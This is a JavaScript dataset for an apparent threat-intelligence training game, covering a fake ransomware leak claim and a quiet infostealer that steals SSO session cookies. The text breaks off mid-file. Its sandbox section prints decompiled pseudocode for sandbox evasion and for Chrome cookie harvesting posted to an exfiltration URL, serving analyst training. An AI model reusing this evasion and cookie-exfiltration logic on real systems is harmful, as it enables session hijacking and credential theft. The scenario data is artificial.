/* ==========================================================================
   SENTINEL OS // Case 18 Dataset (INC-2026-18)
   "Telegram Leak Verification & Infostealer Triage" (Real-World CTI)
   Locked Hardcore Mode · Dead Ends (Deleted Telegram Channel + Recycled Hoax
   Ransomware Leak + Stale WHOIS/Shodan + 0/90 Clean VT + Sandbox Evasion)
   · Ghidra Decompiler · Timeline Day 1 -> Day 10 · Partner MISP Alert
   · Quiet Real Infostealer Session-Cookie Compromise · CTI Assessment & BLUF
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS) {
    console.error('[case18.js] window.CTIOS is not loaded.');
    return;
  }

  const STEALER_SHA256 =
    '4b9f22c18d7a6e0351f4c8902a7b6d1e3c5a8f9012d4e6b7a8c90f12345678ab';

  const case18Data = {
    caseId: 'INC-2026-18',
    shortLabel: 'INC-2026-18 — Telegram Leak & Infostealer Triage (Real-World CTI)',
    title: 'Telegram Leak Verification & Infostealer Triage',
    difficulty: 'Real-World CTI',
    forceHardcore: true,
    affectedAsset: 'MKT-WKSTN-12 (l.berger) / SSO-IDP-01',
    hqLocation: {
      label: 'Meridian HQ (Frankfurt, DE)',
      lat: 50.1109,
      lon: 8.6821
    },

    /* ----------------------------------------------------------------------
       1. Mail Client Dataset (Day 1)
       ---------------------------------------------------------------------- */
    emails: [
      {
        id: 'mail-1801',
        folder: 'Inbox',
        unread: true,
        escalated: true,
        fromName: 'Office of the CISO',
        fromEmail: 'ciso-office@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        cc: 'm.novak@meridian-logistics.eu',
        subject: '[URGENT] VORTEX LOCK Claims 420 GB Meridian ERP Breach on Telegram — Verify Immediately',
        date: '2026-11-05 08:30 UTC',
        dateHeader: 'Thu, 05 Nov 2026 08:30:11 +0000',
        snippet: 'External media inquiry about VORTEX LOCK claiming 420 GB dump on @vortex_lock_vip...',
        attachments: [],
        body:
          'CTI Team,\n\n' +
          'Legal just received an urgent press inquiry claiming a ransomware actor named VORTEX LOCK posted a 420 GB archive ("meridian_full_dump_2026.7z") from our ERP database on Telegram (@vortex_lock_vip and leak-aggregator channels).\n\n' +
          'Before we trigger GDPR regulatory notification, we need rapid verification:\n' +
          '1. Is the VORTEX LOCK 420 GB leak authentic, or a recycled hoax?\n' +
          '2. Are there ANY quiet real compromises happening in our telemetry while everyone is distracted by the loud claim?\n\n' +
          '— Office of the CISO',
        rawSource:
          'From: Office of the CISO <ciso-office@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Subject: [URGENT] VORTEX LOCK Claims 420 GB Meridian ERP Breach on Telegram — Verify Immediately\n' +
          'Date: Thu, 05 Nov 2026 08:30:11 +0000\n' +
          'X-Reported-Channel: @vortex_lock_vip\n' +
          'X-Claimed-Actor: VORTEX LOCK'
      },
      {
        id: 'mail-1802',
        folder: 'Inbox',
        unread: true,
        escalated: false,
        fromName: 'IT Helpdesk Triage',
        fromEmail: 'helpdesk@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        cc: '',
        subject: 'FYI: Low-Priority Endpoint Alert on MKT-WKSTN-12 (l.berger) — Probably Benign',
        date: '2026-11-05 08:42 UTC',
        dateHeader: 'Thu, 05 Nov 2026 08:42:49 +0000',
        snippet: 'User ran pdf_studio_pro_patch.exe; VT came back 0/90 Clean and sandbox showed 0 C2 traffic...',
        attachments: [
          {
            filename: 'pdf_studio_pro_patch.exe',
            size: '612.4 KB',
            sha256: STEALER_SHA256
          }
        ],
        body:
          'Hi CTI,\n\n' +
          'Probably unrelated to the VORTEX LOCK panic, but marketing analyst Lukas Berger (l.berger on MKT-WKSTN-12) ran an unauthorized PDF editor crack (pdf_studio_pro_patch.exe) earlier this morning.\n' +
          'Our automated triage closed it as low-priority because VirusTotal returned 0/90 Clean, WHOIS for the contacted domain font-assets-cdn[.]xyz looked like a legitimate Swedish font studio, and our dynamic sandbox captured zero network traffic.\n\n' +
          'Attaching the hash just in case you want a second pair of eyes.\n\n' +
          '— IT Helpdesk',
        rawSource:
          'From: IT Helpdesk Triage <helpdesk@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Subject: FYI: Low-Priority Endpoint Alert on MKT-WKSTN-12 (l.berger) — Probably Benign\n' +
          'Date: Thu, 05 Nov 2026 08:42:49 +0000\n' +
          'X-Sample-SHA256: ' + STEALER_SHA256
      }
    ],

    /* ----------------------------------------------------------------------
       2. SIEM / Proxy / Auth Logs (Day 1)
       ---------------------------------------------------------------------- */
    logs: [
      {
        id: 'EVT-18001',
        timestamp: '2026-11-05 06:00:05',
        host: 'ERP-DB-01',
        eventType: 'Process',
        type: 'process',
        source: 'pg_backup',
        summary: 'Scheduled nightly encrypted backup completed to internal vault (0 external transfers)',
        details: { user: 'postgres', dest: '10.42.99.10 (Backup-Vault)', bytes: '418 GB', status: 'verified-internal' }
      },
      {
        id: 'EVT-18002',
        timestamp: '2026-11-05 07:12:41',
        host: 'ERP-DB-01',
        eventType: 'Network',
        type: 'network',
        source: 'Firewall-Int',
        summary: 'Outbound internet egress audit on ERP-DB-01: 0 external connections in past 30 days',
        details: { host: 'ERP-DB-01', externalBytesOut: 0, policy: 'DENY-ALL-EGRESS', verdict: 'no-exfiltration-observed' }
      },
      {
        id: 'EVT-18003',
        timestamp: '2026-11-05 07:48:19',
        host: 'MKT-WKSTN-12',
        eventType: 'Process',
        type: 'process',
        source: 'EDR-Win',
        summary: 'l.berger executed C:\\Users\\l.berger\\Downloads\\pdf_studio_pro_patch.exe',
        details: {
          user: 'MERIDIAN\\l.berger',
          pid: 6218,
          cmdline: '"C:\\Users\\l.berger\\Downloads\\pdf_studio_pro_patch.exe" /silent',
          sha256: STEALER_SHA256
        }
      },
      {
        id: 'EVT-18004',
        timestamp: '2026-11-05 07:48:24',
        host: 'MKT-WKSTN-12',
        eventType: 'Process',
        type: 'process',
        source: 'EDR-Win',
        summary: 'pdf_studio_pro_patch.exe read Chromium Cookies & Local State DPAPI files',
        details: {
          user: 'MERIDIAN\\l.berger',
          pid: 6218,
          targetFiles: 'AppData\\Local\\Google\\Chrome\\User Data\\Default\\Network\\Cookies; Local State',
          notes: 'Flagged informational only (VT 0/90 Clean)'
        }
      },
      {
        id: 'EVT-18005',
        timestamp: '2026-11-05 07:48:27',
        host: 'MKT-WKSTN-12',
        eventType: 'DNS',
        type: 'dns',
        source: 'DNS-Client',
        summary: 'Query A font-assets-cdn.xyz -> 45.142.212.91',
        details: { clientIp: '10.42.24.112', query: 'font-assets-cdn.xyz', rtype: 'A', answer: '45.142.212.91', ttl: 120 }
      },
      {
        id: 'EVT-18006',
        timestamp: '2026-11-05 07:48:29',
        host: 'MKT-WKSTN-12',
        eventType: 'Network',
        type: 'network',
        source: 'Proxy-EU',
        summary: 'HTTPS POST https://font-assets-cdn.xyz/gate/collect -> 45.142.212.91:443 (bytesOut=84120)',
        details: {
          srcIp: '10.42.24.112',
          dstIp: '45.142.212.91',
          dstPort: 443,
          sni: 'font-assets-cdn.xyz',
          bytesOut: 84120,
          contentType: 'application/octet-stream'
        }
      },
      {
        id: 'EVT-18007',
        timestamp: '2026-11-05 08:05:14',
        host: 'SSO-IDP-01',
        eventType: 'Network',
        type: 'vpn',
        source: 'Meridian-SSO',
        summary: 'Normal FIDO2 MFA login for l.berger from corporate office IP 194.138.12.5',
        details: { user: 'l.berger@meridian-logistics.eu', srcIp: '194.138.12.5', mfa: 'WebAuthn-Passkey', status: 'Success' }
      },
      {
        id: 'EVT-18008',
        timestamp: '2026-11-05 08:19:50',
        host: 'MKT-WKSTN-12',
        eventType: 'Network',
        type: 'network',
        source: 'Proxy-EU',
        summary: 'HTTPS GET https://assets.adobe.com/fonts/kit.css (200 OK)',
        details: { srcIp: '10.42.24.112', dstIp: '151.101.66.217', dstPort: 443, sni: 'assets.adobe.com' }
      }
    ],

    /* ----------------------------------------------------------------------
       3. OSINT Repository (Day 1 — Dead Ends, Recycled Hoax, Stale Cache, 0/90 VT)
       ---------------------------------------------------------------------- */
    osint: {
      virustotal: {
        'font-assets-cdn.xyz': {
          indicator: 'font-assets-cdn.xyz',
          type: 'Domain',
          verdict: 'clean',
          detections: 0,
          totalEngines: 90,
          metadata: {
            'Current A Record': '45.142.212.91',
            'Reputation Note': '0/90 Clean — previously benign expired domain drop-caught 5 days ago'
          },
          tags: ['expired-domain', 'zero-detections', 'newly-repointed'],
          vendors: [
            { engine: 'CrowdStrike', result: 'Clean' },
            { engine: 'Google Safe Browsing', result: 'Clean' },
            { engine: 'Kaspersky', result: 'Clean' },
            { engine: 'ESET', result: 'Undetected' }
          ]
        },
        [STEALER_SHA256]: {
          indicator: STEALER_SHA256,
          type: 'Win32 PE Executable (pdf_studio_pro_patch.exe)',
          verdict: 'clean',
          detections: 0,
          totalEngines: 90,
          metadata: {
            'Filename': 'pdf_studio_pro_patch.exe',
            'File Type': 'PE32+ GUI Executable (packed with custom stub)',
            'First Submission': '2026-11-05 08:10 UTC',
            'Reputation Note': '0/90 Clean — freshly crypted infostealer build evading static AV'
          },
          tags: ['pe32+', 'fresh-build', 'zero-detections'],
          vendors: [
            { engine: 'Microsoft Defender', result: 'Undetected' },
            { engine: 'CrowdStrike', result: 'Undetected' },
            { engine: 'SentinelOne', result: 'Undetected' },
            { engine: 'Bitdefender', result: 'Undetected' }
          ]
        },
        '45.142.212.91': {
          indicator: '45.142.212.91',
          type: 'IPv4 Address',
          verdict: 'clean',
          detections: 2,
          totalEngines: 90,
          metadata: {
            'ASN': 'AS49505 BulletCloud / Offshore Hosting (MD)',
            'Context': 'Recently provisioned stealer log collection gate (port 443)'
          },
          tags: ['offshore-vps', 'low-detection'],
          vendors: [
            { engine: 'AbuseIPDB', result: 'Suspicious' },
            { engine: 'CrowdStrike', result: 'Undetected' }
          ]
        }
      },

      whois: {
        'font-assets-cdn.xyz': {
          query: 'font-assets-cdn.xyz',
          registrar: 'Loopia AB [STALE WHOIS CACHE: 2024-09-12]',
          created: '2021-04-10',
          expires: '2026-10-28 (EXPIRED / DROP-CAUGHT — STALE CACHE)',
          registrantOrg: 'NordicType Studio AB (DEFUNCT TENANT — cache predates Oct 31 drop-catch)',
          registrantCountry: 'SE',
          abuseContact: 'abuse@loopia-stale.example',
          nameServers: ['ns1.nordictype-old.example'],
          status: 'STALE WHOIS CACHE — Domain expired 2026-10-28 and was re-registered via offshore drop-catcher; check Passive DNS!'
        },
        '45.142.212.91': {
          query: '45.142.212.91',
          registrar: 'RIPE NCC',
          created: '2025-02-19',
          expires: 'N/A',
          registrantOrg: 'Chisinau Offshore Dedicated SRL',
          registrantCountry: 'MD',
          abuseContact: 'abuse@offshore-dedi-md.example',
          nameServers: ['ns1.offshore-dedi-md.example'],
          status: 'ALLOCATED PA — Unmanaged bulletproof hosting'
        }
      },

      shodan: {
        '45.142.212.91': {
          ip: '45.142.212.91',
          org: 'Chisinau Offshore Dedicated SRL [STALE SHODAN CACHE: 2026-08-15]',
          asn: 'AS49505',
          location: 'Chisinau, Moldova (MD)',
          ports: [22, 443],
          services: [
            {
              port: 443,
              proto: 'TCP',
              service: 'HTTPS (STALE CACHE — 80 DAYS OLD)',
              banner: 'HTTP/1.1 200 OK\nServer: Apache/2.4.54\nTitle: Default Parking Page\n[WARNING: Shodan scan is stale from August 2026; active Passive DNS shows font-assets-cdn.xyz repointed here 5 days ago.]'
            }
          ]
        }
      },

      shodanAliases: {
        'font-assets-cdn.xyz': '45.142.212.91'
      },

      passiveDns: [
        {
          domain: 'font-assets-cdn.xyz',
          ip: '193.14.90.22',
          recordType: 'A',
          firstSeen: '2021-04-12',
          lastSeen: '2026-10-28',
          asn: 'AS39651',
          org: 'Loopia / NordicType Studio AB (SE)',
          notes: 'Historical benign Swedish web-font studio IP before domain expired on 2026-10-28'
        },
        {
          domain: 'font-assets-cdn.xyz',
          ip: '45.142.212.91',
          recordType: 'A',
          firstSeen: '2026-10-31',
          lastSeen: '2026-11-05',
          asn: 'AS49505',
          org: 'Chisinau Offshore Dedicated SRL (MD)',
          notes: 'DROP-CATCH REPOINTING: Expired domain hijacked 5 days ago and pointed to offshore stealer gate!'
        }
      ],

      tlsFavicon: [
        {
          pivotType: 'TLS Certificate',
          title: 'Offshore Stealer Gate Certificate (font-assets-cdn.xyz)',
          fingerprint: 'sha256:aa12bc34de56ff78901234567890abcdef1234567890abcdef1234567890abcd',
          jarm: '27d27d27d00027d00042d42d0000001e3f2a4b',
          faviconHash: '814209512',
          queryKeys: ['45.142.212.91', 'font-assets-cdn.xyz', '814209512'],
          subject: 'CN=font-assets-cdn.xyz',
          issuer: 'CN=ZeroSSL RSA Domain Secure Site CA',
          validFrom: '2026-10-31',
          validTo: '2027-01-29',
          verdict: 'malicious',
          notes: 'Fresh 90-day ZeroSSL cert issued on 2026-10-31 immediately after drop-catching font-assets-cdn.xyz.',
          linkedHosts: [
            {
              ip: '45.142.212.91',
              domain: 'font-assets-cdn.xyz',
              port: 443,
              service: 'HTTPS Stealer Collector (/gate/collect)',
              asn: 'AS49505 Chisinau Offshore (MD)',
              firstSeen: '2026-10-31',
              lastSeen: '2026-11-05'
            }
          ]
        }
      ],

      geoip: {
        '45.142.212.91': {
          ip: '45.142.212.91',
          city: 'Chisinau',
          country: 'Moldova (MD)',
          lat: 47.0105,
          lon: 28.8638,
          asn: 'AS49505',
          org: 'Chisinau Offshore Dedicated SRL',
          verdict: 'malicious',
          context: 'Drop-caught domain font-assets-cdn.xyz stealer exfiltration server.'
        },
        '194.138.12.5': {
          ip: '194.138.12.5',
          city: 'Frankfurt',
          country: 'Germany (DE)',
          lat: 50.1109,
          lon: 8.6821,
          asn: 'AS3320',
          org: 'Meridian Corporate Office Egress',
          verdict: 'clean',
          context: 'Legitimate Meridian HQ office IP.'
        }
      },

      codepaste: [
        {
          id: 'cp-1801',
          platform: 'Pastebin / Breach Verification Index',
          title: '2022 EuroCargo Third-Party Freight Partner Public Leak Manifest',
          author: 'breach-archive-bot',
          date: '2022-08-19',
          repo: 'public-breach-manifests/eurocargo-2022.txt',
          snippet:
            '# Publicly leaked 2022 EuroCargo (defunct shipping broker) archive:\n' +
            '- invoice_2022_archive.csv (SHA-256: 22a1b4c9e018273645a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d8e7)\n' +
            '- vendor_list_2021.xlsx (SHA-256: 99d8c7b6a5f4e3d2c1b0a9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c3b2a1f0e9d8)\n' +
            '# NOTE: Multiple extortion hoaxers routinely repackage this 2022 CSV/XLSX set and claim fresh breaches of Meridian and other EU shippers.'
        }
      ],

      forum: [],

      darkwebMonitor: [
        {
          id: 'dw-1801',
          sourceType: 'Telegram Channel',
          channel: '@vortex_lock_vip',
          handle: 'vortex_admin',
          timestamp: '2026-11-05 04:12 UTC',
          title: '[DEAD END] Channel Deleted / Private Invite Expired',
          body:
            'Collection notice: Telegram channel @vortex_lock_vip was deleted or switched to a private invite-only group prior to crawler capture. Zero live posts or payloads retrievable from this handle.',
          tags: ['dead-end', 'deleted-channel', 'vortex-lock'],
          metadata: { status: 'CHANNEL_DELETED', archivedPosts: '0' },
          linkedIndicators: []
        },
        {
          id: 'dw-1802',
          sourceType: 'Ransomware Leak Site',
          channel: 'vortexlock-leaks.onion (Mirror)',
          handle: 'VORTEX LOCK',
          timestamp: '2026-11-05 06:15 UTC',
          title: 'MERIDIAN LOGISTICS EU — 420 GB FULL 2026 ERP DUMP (AUCTION $250,000)',
          body:
            'We breached Meridian Logistics EU ERP servers and exfiltrated 420 GB of 2026 financial records! Pay within 48h or all files go public.\n' +
            'Proof sample files included:\n' +
            '- invoice_2022_archive.csv (SHA-256: 22a1b4c9e018273645a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d8e7)\n' +
            '- vendor_list_2021.xlsx (SHA-256: 99d8c7b6a5f4e3d2c1b0a9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c3b2a1f0e9d8)',
          tags: ['ransomware-claim', 'vortex-lock', 'meridian', 'unverified-leak'],
          metadata: {
            claimedSize: '420 GB',
            sampleFiles: 'invoice_2022_archive.csv, vendor_list_2021.xlsx',
            archiveName: 'meridian_full_dump_2026.7z',
            askingPrice: '$250,000'
          },
          linkedIndicators: ['22a1b4c9e018273645a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d8e7']
        }
      ],

      sandbox: {
        [STEALER_SHA256]: {
          filename: 'pdf_studio_pro_patch.exe',
          sha256: STEALER_SHA256,
          threatLabel: 'Win32.InfoStealer.Suspected (Sandbox Evasion)',
          verdict: 'clean',
          score: 8,
          fileType: 'PE32+ Windows GUI Executable',
          size: '612.4 KB',
          environment: 'Windows 11 Enterprise x64 Sandbox (Detonated 120s — EVASION DETECTED)',
          processTree: [
            {
              depth: 0,
              name: 'pdf_studio_pro_patch.exe',
              pid: 5104,
              cmdline: 'C:\\Sandbox\\pdf_studio_pro_patch.exe (Exited after 0.8s — GetTickCount64() < 15 min & zero mouse delta)'
            }
          ],
          networkActivity: [
            {
              type: 'NONE CAPTURED',
              dest: '—',
              details: 'INCOMPLETE DYNAMIC TELEMETRY: Sample checked system uptime (< 15 min) and mouse cursor movement, detected sandbox environment, and terminated before transmitting C2 traffic. Open the Static Decompiler (Ghidra) subtab to inspect cookie-harvesting & Telegram tagging logic.'
            }
          ],
          persistence: [
            {
              kind: 'No Persistence (Smash-and-Grab Infostealer)',
              path: 'N/A',
              value: 'Steals browser cookies/credentials in a single execution pass then exits.'
            }
          ],
          strings: [
            'GetTickCount64',
            'GetCursorPos',
            '\\Google\\Chrome\\User Data\\Default\\Network\\Cookies',
            'sso.meridian-logistics.eu',
            'https://font-assets-cdn.xyz/gate/collect',
            '#REDLINE_MKT_EU26',
            '@k0b_logs_eu'
          ],
          decompiledCode: [
            {
              name: 'evade_sandbox_checks',
              address: '0x00402100',
              code:
                '/* Ghidra Decompiler — Uptime & Mouse Evasion */\n' +
                'BOOL evade_sandbox_checks(void) {\n' +
                '  POINT p1, p2;\n' +
                '  if (GetTickCount64() < 900000ULL) { // Uptime < 15 minutes\n' +
                '    return TRUE; // Sandbox VM detected -> abort silently\n' +
                '  }\n' +
                '  GetCursorPos(&p1);\n' +
                '  Sleep(1500);\n' +
                '  GetCursorPos(&p2);\n' +
                '  return (p1.x == p2.x && p1.y == p2.y);\n' +
                '}'
            },
            {
              name: 'harvest_browser_cookies',
              address: '0x00402340',
              code:
                '/* Ghidra Decompiler — Session Cookie Theft & Telegram Reseller Tagging */\n' +
                'static const char *EXFIL_GATE = "https://font-assets-cdn.xyz/gate/collect";\n' +
                'static const char *BUILD_TAG  = "#REDLINE_MKT_EU26";\n' +
                'static const char *RESELLER   = "@k0b_logs_eu";\n' +
                '\n' +
                'int harvest_browser_cookies(void) {\n' +
                '  if (evade_sandbox_checks()) {\n' +
                '    return 0; // Produce 0 network telemetry inside sandbox\n' +
                '  }\n' +
                '  // Decrypt Chromium DPAPI key from Local State & extract active SSO cookies\n' +
                '  uint8_t *zip_buf = pack_chrome_cookies("sso.meridian-logistics.eu", "MS_SSO_SID");\n' +
                '  // Tag archive for automated Telegram stealer-log market ingestion\n' +
                '  http_post_multipart(EXFIL_GATE, BUILD_TAG, RESELLER, zip_buf);\n' +
                '  return 1;\n' +
                '}'
            }
          ]
        }
      },

      dns: {
        'font-assets-cdn.xyz': {
          A: ['45.142.212.91']
        }
      },

      strings: {
        'pdf_studio_pro_patch.exe': [
          'https://font-assets-cdn.xyz/gate/collect',
          'sso.meridian-logistics.eu',
          'MS_SSO_SID',
          '#REDLINE_MKT_EU26',
          '@k0b_logs_eu'
        ]
      }
    },

    /* ----------------------------------------------------------------------
       4. MISP / Team Intel Feed (Day 1 Baseline — Proves VORTEX LOCK Hoax)
       ---------------------------------------------------------------------- */
    mispFeed: [
      {
        id: 'MISP-2026-8410',
        title: 'Hoax Alert: VORTEX LOCK Repackaging 2022 EuroCargo Leak to Extort EU Logistics Firms',
        timestamp: '2026-11-04 18:20 UTC',
        tlp: 'TLP:GREEN',
        author: 'EU-Logistics ISAC Partner',
        threatLevel: 'Low',
        notes:
          'Multiple ISAC members received extortion threats from VORTEX LOCK claiming fresh 400+ GB ERP breaches. Forensic hash comparison confirmed the "proof" files (invoice_2022_archive.csv, vendor_list_2021.xlsx) are verbatim copies of the public August 2022 EuroCargo third-party breach. Treat VORTEX LOCK claims citing these hashes as a recycled hoax (False Positive for ransomware breach).',
        tags: ['hoax', 'recycled-leak', 'vortex-lock', 'false-positive-ransomware'],
        attributes: [
          {
            type: 'sha256',
            value: '22a1b4c9e018273645a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d8e7',
            comment: 'Recycled 2022 EuroCargo invoice_2022_archive.csv (NOT a 2026 Meridian breach)'
          }
        ]
      }
    ],

    /* ----------------------------------------------------------------------
       5. Timeline Progression (Day 1 -> Day 10) with Phase Lead Gating
       ---------------------------------------------------------------------- */
    timeline: {
      phases: [
        {
          id: 'day1',
          label: 'Day 1',
          date: '2026-11-05',
          summary: 'Debunk VORTEX LOCK hoax & uncover quiet infostealer on MKT-WKSTN-12',
          requiredLeads: [
            {
              id: 'c18_darkweb_hoax',
              sources: ['darkweb'],
              matches: ['vortex', 'meridian', '*', 'all', '22a1b4c9']
            },
            {
              id: 'c18_verify_hoax',
              sources: ['codepaste', 'misp'],
              matches: ['misp-2026-8410', 'vortex', '22a1b4c9', 'invoice_2022_archive', 'eurocargo']
            },
            {
              id: 'c18_pdns_dropcatch',
              sources: ['passivedns'],
              matches: ['font-assets-cdn.xyz', '45.142.212.91']
            },
            {
              id: 'c18_decompiler_stealer',
              sources: ['decompiler'],
              matches: ['pdf_studio_pro_patch.exe', STEALER_SHA256]
            }
          ],
          monitorPrompt:
            'Deploy a Live Monitor on the stealer reseller handle, build tag, or C2 indicator uncovered in the Static Decompiler (or a YARA rule) to catch Meridian logs appearing on Telegram markets.',
          monitorAccepts: [
            '@k0b_logs_eu',
            'k0b_logs_eu',
            'redline_mkt_eu26',
            'font-assets-cdn.xyz',
            '45.142.212.91',
            'ms_sso_sid',
            'pdf_studio_pro_patch',
            'rule '
          ],
          advanceButtonLabel: 'Deploy Monitor & Advance to Day 10'
        },
        {
          id: 'day10',
          label: 'Day 10',
          date: '2026-11-15',
          summary: 'Monitor hit: Telegram stealer-log sale & Partner MISP SSO cookie-replay alert',
          toastTitle: 'LIVE MONITOR HIT // Day 10 (INC-2026-18)',
          toastBody:
            'Monitor matched @k0b_logs_eu posting #REDLINE_MKT_EU26 cookies on Telegram + EU-ISAC posted an urgent MISP cookie-replay alert (185.220.102.244)!',
          teamchat: [
            {
              channelId: 'inc-triage',
              author: 'Marek Novák',
              initials: 'MN',
              role: 'Lead CTI Analyst',
              kind: 'mentor',
              time: 'Day 10 · 14:22',
              body:
                'CRITICAL MONITOR HIT: Your Day 1 monitor on @k0b_logs_eu / #REDLINE_MKT_EU26 just triggered! ' +
                'A fresh Telegram stealer-log listing went live advertising l.berger\'s Meridian SSO cookies, and EU-ISAC just dropped MISP-2026-8904 confirming live cookie-replay attempts from 185.220.102.244. Check Darkweb / TG, MISP Feed, and LogViewer immediately!'
            }
          ],
          extraEmails: [
            {
              id: 'mail-1803',
              folder: 'Inbox',
              unread: true,
              escalated: true,
              fromName: 'Identity & Access Ops',
              fromEmail: 'iam-ops@meridian-logistics.eu',
              to: 'cti-desk@meridian-logistics.eu',
              cc: 'ciso-office@meridian-logistics.eu',
              subject: '[DAY 10 ALERT] MFA-Bypassed Session Cookie Replay for l.berger from 185.220.102.244',
              date: '2026-11-15 14:20 UTC',
              dateHeader: 'Sun, 15 Nov 2026 14:20:03 +0000',
              snippet: 'Active MS_SSO_SID session cookie for l.berger replayed from residential proxy 185.220.102.244...',
              attachments: [],
              body:
                'CTI Team,\n\n' +
                'Thank goodness you didn\'t stop after debunking the VORTEX LOCK hoax. ' +
                'Fifteen minutes ago, SSO-IDP-01 logged an active session cookie (MS_SSO_SID) originally issued to l.berger on MKT-WKSTN-12 being replayed without an MFA prompt from residential proxy 185.220.102.244.\n\n' +
                'We have revoked all active sessions for l.berger. Please inspect the Day 10 Telegram listing, MISP-2026-8904, and SSO logs, then submit your final CTI Assessment & BLUF Executive Report.\n\n' +
                '— IAM Operations',
              rawSource:
                'From: Identity & Access Ops <iam-ops@meridian-logistics.eu>\n' +
                'To: cti-desk@meridian-logistics.eu\n' +
                'Subject: [DAY 10 ALERT] MFA-Bypassed Session Cookie Replay for l.berger from 185.220.102.244\n' +
                'Date: Sun, 15 Nov 2026 14:20:03 +0000'
            }
          ],
          extraLogs: [
            {
              id: 'EVT-18009',
              timestamp: '2026-11-15 14:04:18',
              host: 'SSO-IDP-01',
              eventType: 'Network',
              type: 'vpn',
              source: 'Meridian-SSO',
              summary: 'ALERT: Session cookie MS_SSO_SID for l.berger replayed without MFA from proxy 185.220.102.244',
              details: {
                user: 'l.berger@meridian-logistics.eu',
                srcIp: '185.220.102.244',
                cookieId: 'MS_SSO_SID_9f44c2',
                originHost: 'MKT-WKSTN-12',
                mfaPrompt: 'Bypassed (Valid Stolen Session Cookie)',
                action: 'Session Revoked by IAM-Ops'
              }
            },
            {
              id: 'EVT-18010',
              timestamp: '2026-11-15 14:05:02',
              host: 'SSO-IDP-01',
              eventType: 'Network',
              type: 'network',
              source: 'SharePoint-Audit',
              summary: 'Unauthorized access attempt to /sites/eu-partners/pricing by l.berger session from 185.220.102.244 (Blocked on revoke)',
              details: { user: 'l.berger@meridian-logistics.eu', srcIp: '185.220.102.244', resource: '/sites/eu-partners/pricing' }
            }
          ],
          extraMispEvents: [
            {
              id: 'MISP-2026-8904',
              title: 'Active Infostealer Cookie Sale (#REDLINE_MKT_EU26) & SSO Session Replay (185.220.102.244)',
              timestamp: '2026-11-15 14:18 UTC',
              tlp: 'TLP:AMBER',
              author: 'EU-ISAC Credential Intelligence Partner',
              threatLevel: 'High',
              notes:
                'Partner darkweb sensor captured stealer-log reseller @k0b_logs_eu listing fresh corporate browser session cookies tagged #REDLINE_MKT_EU26 originating from Meridian Logistics EU (user: l.berger, host: MKT-WKSTN-12).\n' +
                'Buyer access telemetry correlates active session-cookie replay (T1539 / T1550.004) from residential proxy exit 185.220.102.244 targeting sso.meridian-logistics.eu. Immediate session revocation and credential reset recommended.',
              tags: [
                'infostealer:redline-variant',
                'tag:REDLINE_MKT_EU26',
                'telegram:@k0b_logs_eu',
                'cookie-replay',
                'tlp:amber'
              ],
              attributes: [
                { type: 'telegram-handle', value: '@k0b_logs_eu', comment: 'Stealer log reseller listing Meridian cookies', pivotTab: 'darkweb' },
                { type: 'ip-src', value: '185.220.102.244', comment: 'Proxy IP replaying l.berger stolen MS_SSO_SID cookie' },
                { type: 'domain', value: 'font-assets-cdn.xyz', comment: 'Drop-caught infostealer exfiltration domain' },
                { type: 'ip-dst', value: '45.142.212.91', comment: 'Offshore stealer collection server' }
              ]
            }
          ],
          extraOsint: {
            virustotal: {
              '185.220.102.244': {
                indicator: '185.220.102.244',
                type: 'IPv4 Address',
                verdict: 'malicious',
                detections: 24,
                totalEngines: 90,
                metadata: {
                  'ASN': 'AS205100 F3 Netze / Residential Proxy Exit (DE)',
                  'Context': 'Anonymizing proxy used to replay stolen Meridian SSO session cookies'
                },
                tags: ['proxy-exit', 'cookie-replay', 'session-hijack'],
                vendors: [
                  { engine: 'CrowdStrike', result: 'Malicious (Session Hijack Proxy)' },
                  { engine: 'AbuseIPDB', result: '98% Confidence Malicious' }
                ]
              }
            },
            darkwebMonitor: [
              {
                id: 'dw-1803',
                sourceType: 'Stealer Log Market',
                channel: '@k0b_logs_eu_shop',
                handle: '@k0b_logs_eu',
                timestamp: '2026-11-15 13:55 UTC',
                title: 'FRESH EU LOGISTICS CORPORATE SSO COOKIES — Batch #884 (#REDLINE_MKT_EU26)',
                body:
                  'Fresh private stealer log from Germany corporate workstation (MKT-WKSTN-12 / l.berger).\n' +
                  'Includes valid sso.meridian-logistics.eu MS_SSO_SID session cookie + Chrome saved passwords.\n' +
                  'Build tag: #REDLINE_MKT_EU26 | Verified working 10 min ago via proxy 185.220.102.244. DM @k0b_logs_eu ($850 USDT).',
                tags: ['stealer-log', 'REDLINE_MKT_EU26', 'sso-cookies', 'meridian'],
                metadata: {
                  stealerFamily: 'RedLine-Custom',
                  buildTag: '#REDLINE_MKT_EU26',
                  victimHost: 'MKT-WKSTN-12 (l.berger)',
                  price: '$850 USDT'
                },
                linkedIndicators: ['185.220.102.244', '45.142.212.91', 'font-assets-cdn.xyz']
              }
            ],
            geoip: {
              '185.220.102.244': {
                ip: '185.220.102.244',
                city: 'Berlin',
                country: 'Germany (DE)',
                lat: 52.52,
                lon: 13.405,
                asn: 'AS205100',
                org: 'F3 Netze Proxy Exit',
                verdict: 'malicious',
                context: 'Day 10 session-cookie replay proxy targeting sso.meridian-logistics.eu.'
              }
            }
          }
        }
      ]
    },

    /* ----------------------------------------------------------------------
       6. TeamChat Briefing (Hardcore Locked — No Mentor Hints)
       ---------------------------------------------------------------------- */
    teamchat: {
      triageChannelName: 'inc-2026-18-triage',
      triageTopic: 'INC-2026-18 · Real-World CTI · Telegram Leak Verification & Infostealer Triage',
      dmIntro:
        'Welcome to INC-2026-18 (Real-World CTI). Hardcore Mode is locked — no mentor hints available. ' +
        'The CISO needs urgent verification on a loud 420 GB VORTEX LOCK Telegram breach claim, while IT Helpdesk forwarded a "probably benign" 0/90 Clean file from MKT-WKSTN-12. ' +
